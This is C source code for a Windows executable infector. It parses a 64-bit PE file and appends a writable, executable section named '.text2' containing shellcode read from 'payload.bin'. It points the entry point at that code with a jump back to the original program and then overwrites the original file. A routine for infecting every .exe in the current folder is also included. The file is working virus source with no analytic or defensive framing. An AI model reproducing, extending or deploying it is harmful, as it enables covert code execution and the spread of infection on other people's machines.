#include <windows.h>
#include <stdio.h>
#include <Winternl.h>
// #define eprintf(...) fprintf(stderr, __VA_ARGS__)

#define PAGE 0x1000

// align up, e.g align(0x188, 0x200) = 0x200, align(0x388, 0x200) = 0x400, align(0x1000, 0x200) =
// 0x1000
DWORD align(DWORD input, DWORD alignment) {
	return (input + alignment - 1) / alignment * alignment;
}

int my_strlen(const char *s) {
	int len = 0;
	while (s[len] != '\0') {
		++len;
	}
	return len;
}

// only return 0 if same, else 1
int my_strcmp(const char *s1, const char *s2) {
	while (*s1 == *s2) {
		if (*s1 == '\0')
			return 0;
		++s1;
		++s2;
	}
	return 1;
}

void my_memcpy(void *dst, void *src, DWORD len) {
	for (DWORD i = 0; i != len; ++i) {
		*((BYTE *)dst + i) = *((BYTE *)src + i);
	}
}

void my_memset(void *dst, BYTE byte, DWORD len) {
	for (DWORD i = 0; i != len; ++i) {
		*((BYTE *)dst + i) = byte;
	}
}

// infect by adding new section, in that section have our code which should also be this function
// but bigger
int infect(const char *name) {
	HANDLE h_file_in = CreateFileA(name, GENERIC_READ, 0, NULL, OPEN_EXISTING, 0, NULL);
	if (h_file_in == INVALID_HANDLE_VALUE) {
		// eprintf("cannot open file %s\n", name);
		return 1;
	}

	DWORD bytes_read;
	DWORD bytes_write;
	char page[PAGE];
	DWORD size_of_new_code = 10 * PAGE;

	int len = my_strlen(name);
	char new_name[256];
	for (int i = 0; i < len - 4; ++i) {
		new_name[i] = name[i];
	}
	new_name[len - 4] = '\0';
	const char *infected = "-infected.exe";
	for (int i = 0; i < 13; ++i) {
		new_name[len - 4 + i] = infected[i];
	}
	new_name[len + 9] = '\0';

	IMAGE_DOS_HEADER dos_header;
	ReadFile(h_file_in, &dos_header, sizeof dos_header, &bytes_read, NULL);

	if (dos_header.e_magic != IMAGE_DOS_SIGNATURE) { // "MZ"
		// eprintf("%s not a valid PE file\n", name);
		CloseHandle(h_file_in);
		return 1;
	}

	// Go to PE header
	SetFilePointerEx(h_file_in, (LARGE_INTEGER){.QuadPart = dos_header.e_lfanew}, NULL, FILE_BEGIN);

	// --- Read NT Headers ---
	IMAGE_NT_HEADERS64 nt_headers;
	ReadFile(h_file_in, &nt_headers, sizeof nt_headers, &bytes_read, NULL);

	if (nt_headers.Signature != IMAGE_NT_SIGNATURE) { // "PE\0\0"
		// eprintf("%s invalid PE signature\n", name);
		CloseHandle(h_file_in);
		return 1;
	}

	// --- Print some info ---
	// printf("Machine: 0x%X\n", nt_headers.FileHeader.Machine);
	// printf("Number of sections: %d\n", nt_headers.FileHeader.NumberOfSections);
	// printf("Entry point: 0x%X\n", nt_headers.OptionalHeader.AddressOfEntryPoint);
	// printf("Image base: 0x%p\n", (void *)nt_headers.OptionalHeader.ImageBase);

	// --- Read section headers ---
	IMAGE_SECTION_HEADER section;

	// first section is usually .text and is placed first, so we get to there
	DWORD start_of_first_section = 0;
	DWORD last_virtual_address = 0;
	DWORD last_raw_data = 0;

	for (int i = 0; i < nt_headers.FileHeader.NumberOfSections; i++) {
		ReadFile(h_file_in, &section, sizeof section, &bytes_read, NULL);
		if (my_strcmp(section.Name, ".text2") == 0) {
			printf("`already infected [%s], stopping...\n", name);
			CloseHandle(h_file_in);
			return 1;
		}
		// printf("\nSection %d:\n", i + 1);
		// printf("Name: %.8s\n", section.Name);
		// printf("Virtual Address: 0x%X\n", section.VirtualAddress);
		// printf("Virtual Size: 0x%X\n", section.Misc.VirtualSize);
		// printf("Raw Size: 0x%X\n", section.SizeOfRawData);
		// printf("Raw Data Ptr: 0x%X\n", section.PointerToRawData);
		if (i == 0) {
			start_of_first_section = section.PointerToRawData;
		}
		if (last_virtual_address < section.VirtualAddress + section.Misc.VirtualSize) {
			last_virtual_address = section.VirtualAddress + section.Misc.VirtualSize;
		}
		if (last_raw_data < section.PointerToRawData + section.SizeOfRawData) {
			last_raw_data = section.PointerToRawData + section.SizeOfRawData;
		}
	}

	HANDLE h_file_out = CreateFileA(new_name, GENERIC_WRITE, 0, NULL, CREATE_ALWAYS, 0, NULL);

	SetFilePointerEx(h_file_in, (LARGE_INTEGER){.QuadPart = 0}, NULL, FILE_BEGIN);
	// read full header
	ReadFile(h_file_in, page, start_of_first_section, &bytes_read, NULL);

	DWORD old_entry_point = nt_headers.OptionalHeader.AddressOfEntryPoint;
	DWORD new_entry_point = align(last_virtual_address, nt_headers.OptionalHeader.SectionAlignment);

	IMAGE_NT_HEADERS64 new_nt_headers = nt_headers;
	new_nt_headers.FileHeader.NumberOfSections += 1;
	new_nt_headers.OptionalHeader.SizeOfCode += size_of_new_code;
	new_nt_headers.OptionalHeader.SizeOfImage += size_of_new_code;
	new_nt_headers.OptionalHeader.AddressOfEntryPoint =
	    align(last_virtual_address, nt_headers.OptionalHeader.SectionAlignment);
	my_memcpy(page + dos_header.e_lfanew, &new_nt_headers, sizeof new_nt_headers);

	DWORD pos_new_section = dos_header.e_lfanew + (sizeof new_nt_headers) +
	                        (sizeof section * nt_headers.FileHeader.NumberOfSections);
	IMAGE_SECTION_HEADER new_section = {
	    .Name = ".text2",
	    .Misc.VirtualSize = size_of_new_code,
	    .VirtualAddress = align(last_virtual_address, nt_headers.OptionalHeader.SectionAlignment),
	    .SizeOfRawData = size_of_new_code,
	    .PointerToRawData = align(last_raw_data, nt_headers.OptionalHeader.FileAlignment),
	    .PointerToRelocations = 0,
	    .PointerToLinenumbers = 0,
	    .NumberOfRelocations = 0,
	    .NumberOfLinenumbers = 0,
	    .Characteristics =
	        IMAGE_SCN_CNT_CODE | IMAGE_SCN_MEM_READ | IMAGE_SCN_MEM_WRITE | IMAGE_SCN_MEM_EXECUTE};
	my_memcpy(page + pos_new_section, &new_section, sizeof new_section);

	WriteFile(h_file_out, page, start_of_first_section, &bytes_write, NULL);

	DWORD current_pos = start_of_first_section;
	while (current_pos < last_raw_data) {
		DWORD to_read = last_raw_data - current_pos;
		if (to_read > PAGE)
			to_read = PAGE;
		BOOL read_result = ReadFile(h_file_in, page, to_read, &bytes_read, NULL);
		current_pos += to_read;
		WriteFile(h_file_out, page, bytes_read, &bytes_write, NULL);
	}

	HANDLE h_payload_file_in =
	    CreateFileA("payload.bin", GENERIC_READ, 0, NULL, OPEN_EXISTING, 0, NULL);
	int page_read = 0;
	int total_read = 0;
	while (page_read < 10) {
		BOOL read_result = ReadFile(h_payload_file_in, page, PAGE, &bytes_read, NULL);
		if (read_result && bytes_read == 0) {
			break;
		}
		page_read += 1;
		total_read += bytes_read;
		if (bytes_read < PAGE) {
			// spam nop for the rest of page
			my_memset(page + bytes_read, 0x90, PAGE - bytes_read);
			// WriteFile(h_file_out, page, PAGE, &bytes_write, NULL);
			break;
		}
		WriteFile(h_file_out, page, PAGE, &bytes_write, NULL);
	}
	if (bytes_read + 5 <= PAGE) {
		// still have space to add jump
		page[bytes_read] = '\xE9';
		*(DWORD *)(page + bytes_read + 1) =
		    0xfffffffb - (total_read + new_entry_point - old_entry_point);
		WriteFile(h_file_out, page, PAGE, &bytes_write, NULL);
	} else {
		WriteFile(h_file_out, page, PAGE, &bytes_write, NULL);
		page_read += 1;
		total_read += (total_read % PAGE);
		my_memset(page, 0x90, PAGE);
		page[0] = '\xE9';
		*(DWORD *)(page + 1) = 0xfffffffb - (total_read + new_entry_point - old_entry_point);
		WriteFile(h_file_out, page, PAGE, &bytes_write, NULL);
	}
	// my_memset(page, 0x90, PAGE);
	// page[0] = '\xE9';
	// *(DWORD *)(page + 1) = 0xfffffffb - (new_entry_point - old_entry_point);
	// WriteFile(h_file_out, page, PAGE, &bytes_write, NULL);

	// spam NOP
	my_memset(page, 0x90, PAGE);
	for (int i = page_read; i < 10; ++i) {
		WriteFile(h_file_out, page, PAGE, &bytes_write, NULL);
	}

	while (1) {
		BOOL read_result = ReadFile(h_file_in, page, PAGE, &bytes_read, NULL);
		if (read_result && bytes_read == 0) {
			break;
		}
		WriteFile(h_file_out, page, bytes_read, &bytes_write, NULL);
	}

	CloseHandle(h_file_in);
	CloseHandle(h_file_out);

	if (!ReplaceFileA(name, new_name, NULL, REPLACEFILE_IGNORE_MERGE_ERRORS, NULL, NULL)) {
		printf("%s", "ReplaceFile failed\n");
		return 3;
	}
	return 0;
}

void infect_all_cwd() {
	WIN32_FIND_DATAA find_file_data;
	HANDLE h_find_file = FindFirstFileA("*", &find_file_data);
	do {
		int len = my_strlen(find_file_data.cFileName);
		if (len > 4) {
			if (my_strcmp(find_file_data.cFileName + len - 4, ".exe") == 0) {
				printf("found exe [%s]\n", find_file_data.cFileName);
				// assume .exe
				infect(find_file_data.cFileName);
			}
		}
	} while (FindNextFileA(h_find_file, &find_file_data));
	FindClose(h_find_file);
}

int main(int argc, char *argv[]) {
	// if (argc < 2) {
	// eprintf("use: %s file.exe\n", argv[0]);
	// 	return 1;
	// }

	// infect_all_cwd();
	infect(argv[1]);

	return 0;
}